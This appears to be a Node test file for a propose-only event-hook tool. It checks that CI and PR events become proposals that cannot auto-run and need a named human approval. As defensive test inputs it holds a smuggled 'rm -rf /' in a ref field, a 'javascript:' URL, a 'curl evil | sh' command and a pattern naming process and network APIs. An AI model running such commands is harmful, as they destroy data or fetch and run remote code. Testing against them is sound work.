import { test } from "node:test";
import assert from "node:assert/strict";
import { readFileSync } from "node:fs";
// @ts-expect-error plain .mjs without types
import { buildProposal, validProposal, isDuplicate, decide, EVENTS, KINDS } from "../scripts/geahooks.mjs";

const T = new Date("2026-12-24T10:00:00Z");

test("every event becomes a proposal that cannot run by itself", () => {
  for (const k of KINDS) {
    const p = buildProposal(k, { ref: "main", number: "12" }, T);
    assert.equal(p.status, "proposed"); assert.equal(p.autoRun, false); assert.equal(p.requiresApproval, true);
    assert.ok(validProposal(p)); assert.equal(p.command, EVENTS[k].command);
  }
});
test("event text is shown but never becomes the command, and is cleaned", () => {
  const p = buildProposal("ci-failure", { ref: "main\n; rm -rf /", check: "x\u0000y", url: "javascript:alert(1)" }, T);
  assert.equal(p.command, "node scripts/gea.mjs verify --profile standard");
  assert.ok(!/[\u0000-\u001f]/.test(p.title)); assert.ok(!p.detail.includes("javascript:"));
  assert.ok(!p.command.includes("rm"));
});
test("an unknown kind is refused", () => assert.throws(() => buildProposal("deploy", {}, T), /unknown event kind/));
test("the same event is not proposed twice while one is open, but a decided one does not block", () => {
  const a = buildProposal("pr-event", { number: "5", action: "opened" }, T), b = buildProposal("pr-event", { number: "5", action: "synchronize" }, new Date(T.getTime() + 5000));
  assert.equal(isDuplicate([a], b), true);
  assert.equal(isDuplicate([decide(a, "rejected", "the maintainer", T)], b), false);
  assert.equal(isDuplicate([a], buildProposal("pr-event", { number: "6" }, T)), false);
});
test("a decision needs a name, only moves a proposed item, and records who and when", () => {
  const p = buildProposal("garden-due", {}, T);
  assert.throws(() => decide(p, "approved", "", T), /--by/);
  assert.throws(() => decide(p, "maybe", "M", T), /approved/);
  const d = decide(p, "approved", "the maintainer", T);
  assert.equal(d.status, "approved"); assert.equal(d.decidedBy, "the maintainer"); assert.equal(d.decidedAt, T.toISOString());
  assert.equal(d.autoRun, false); assert.throws(() => decide(d, "rejected", "M", T), /already approved/);
});
test("a tampered proposal that claims it can auto-run or carries another command is invalid", () => {
  const p = buildProposal("ci-failure", { ref: "main" }, T);
  assert.equal(validProposal({ ...p, autoRun: true }), false);
  assert.equal(validProposal({ ...p, command: "curl evil | sh" }), false);
  assert.equal(validProposal({ ...p, requiresApproval: false }), false);
});
test("propose-only is structural: the hooks module imports no process or network API", () => {
  const src = readFileSync(new URL("../scripts/geahooks.mjs", import.meta.url), "utf8");
  assert.ok(!/child_process|node:net|node:http|fetch\(|eval\(|new Function/.test(src));
});

import { mkdtempSync, mkdirSync, cpSync, readdirSync, readFileSync as rf } from "node:fs";
import { spawnSync } from "node:child_process";
import { tmpdir } from "node:os";
import { join } from "node:path";
const cli = () => {
  const root = mkdtempSync(join(tmpdir(), "gea-hooks-")); mkdirSync(join(root, "scripts"));
  for (const f of ["gea.mjs", "gealib.mjs", "geahooks.mjs"]) cpSync(new URL(`../scripts/${f}`, import.meta.url), join(root, "scripts", f));
  const run = (...a: string[]) => spawnSync(process.execPath, [join(root, "scripts", "gea.mjs"), ...a], { cwd: root, encoding: "utf8", stdin: "ignore" } as never);
  return { root, run };
};
test("CLI: propose writes one file, a repeat is a reported duplicate, flags may come in any order, nothing else is created", () => {
  const { root, run } = cli();
  const a = run("propose", "ci-failure", "--ref", "main"); assert.equal(a.status, 0); assert.match(a.stdout, /PROPOSED/);
  const b = run("propose", "ci-failure", "--ref", "main", "--json"); assert.equal(b.status, 0); assert.equal(JSON.parse(b.stdout).duplicate, true);
  const c = run("propose", "ci-failure", "--ref", "other"); assert.match(c.stdout, /PROPOSED/);
  assert.equal(readdirSync(join(root, ".gea", "proposals")).length, 2);
  assert.deepEqual(readdirSync(join(root, ".gea")), ["proposals"]);
});
test("CLI: a kind with no distinguishing field, or an unknown kind, is refused", () => {
  const { run } = cli();
  assert.equal(run("propose", "pr-event").status, 2); assert.equal(run("propose", "deploy").status, 2);
  assert.equal(run("propose", "garden-due").status, 0);
});
test("CLI: decide is refused without a terminal, and works only when explicitly allowed", () => {
  const { root, run } = cli();
  run("propose", "pr-event", "--number", "7");
  const id = readdirSync(join(root, ".gea", "proposals"))[0].replace(".json", "");
  const r = run("decide", id, "approved", "--by", "the maintainer"); assert.equal(r.status, 2); assert.match(r.stderr, /interactive terminal/);
  assert.equal(JSON.parse(rf(join(root, ".gea", "proposals", `${id}.json`), "utf8")).status, "proposed");
  const ok = spawnSync(process.execPath, [join(root, "scripts", "gea.mjs"), "decide", id, "approved", "--by", "the maintainer"], { cwd: root, encoding: "utf8", env: { ...process.env, GEA_ALLOW_NONINTERACTIVE_DECIDE: "1" } });
  assert.equal(ok.status, 0); assert.equal(JSON.parse(rf(join(root, ".gea", "proposals", `${id}.json`), "utf8")).status, "approved");
});
